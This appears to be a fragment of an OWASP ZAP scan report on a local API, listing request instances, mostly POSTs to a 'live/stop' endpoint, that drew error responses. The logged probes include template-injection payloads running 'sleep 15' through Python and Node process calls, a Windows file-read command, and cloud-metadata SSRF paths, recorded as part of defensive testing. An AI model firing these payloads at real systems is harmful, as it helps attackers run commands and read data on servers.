* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("https://3658263613283088861%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("https://3658263613283088861.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("https://3658263613283088861.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("https://\\3658263613283088861.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("response.write(831,844*545,528)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj 5043*7041 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj#set($x=1384*7177)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj#{7098*6216}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj${3697*3219}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj<%=1211*6456%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj<p th:text=\"${4316*7535}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj{#7148*4157}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj{2678*7181}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj{@3110*9611}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj{@math key=\"5534\" method=\"multiply\" operand=\"2197\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj{{37820|add:29410}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj{{8171*9443}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj{{=7959*4838}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("zj{{print \"8024\" \"4867\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/live/stop/
  * Node Name: `http://127.0.0.1:8765/api/v1/live/stop/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/offline
  * Node Name: `http://127.0.0.1:8765/api/v1/offline ()({system,source,releases:[]})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://127.0.0.1:8765/api/v1/offline/
  * Node Name: `http://127.0.0.1:8765/api/v1/offline/ ()({system,source,releases:[]})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://127.0.0.1:8765/computeMetadata/v1/
  * Node Name: `http://127.0.0.1:8765/computeMetadata/v1/ ()({system,release,params:{input,output}})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `421`
  * Other Info: ``
* URL: http://127.0.0.1:8765/latest/meta-data/
  * Node Name: `http://127.0.0.1:8765/latest/meta-data/ ()({system,release,params:{input,output}})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `421`
  * Other Info: ``
* URL: http://127.0.0.1:8765/metadata/instance
  * Node Name: `http://127.0.0.1:8765/metadata/instance ()({system,release,params:{input,output}})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `421`
  * Other Info: ``
* URL: http://127.0.0.1:8765/metadata/v1
  * Node Name: `http://127.0.0.1:8765/metadata/v1 ()({system,release,params:{input,output}})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `421`
  * Other Info: ``
* URL: http://127.0.0.1:8765/opc/v1/instance/
  * Node Name: `http://127.0.0.1:8765/opc/v1/instance/ ()({system,release,params:{input,output}})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `421`
  * Other Info: ``
* URL: http://127.0.0.1:8765/opc/v2/instance/
  * Node Name: `http://127.0.0.1:8765/opc/v2/instance/ ()({system,release,params:{input,output}})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `421`
  * Other Info: ``
* URL: http://127.0.0.1:8765/openstack/latest/meta_data.json
  * Node Name: `http://127.0.0.1:8765/openstack/latest/meta_data.json ()({system,release,params:{input,output}})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `421`
  * Other Info: ``


Instances: 143

### Solution



### Reference



#### CWE Id: [ 388 ](https://cwe.mitre.org/data/definitions/388.html)


#### WASC Id: 20

#### Source ID: 4


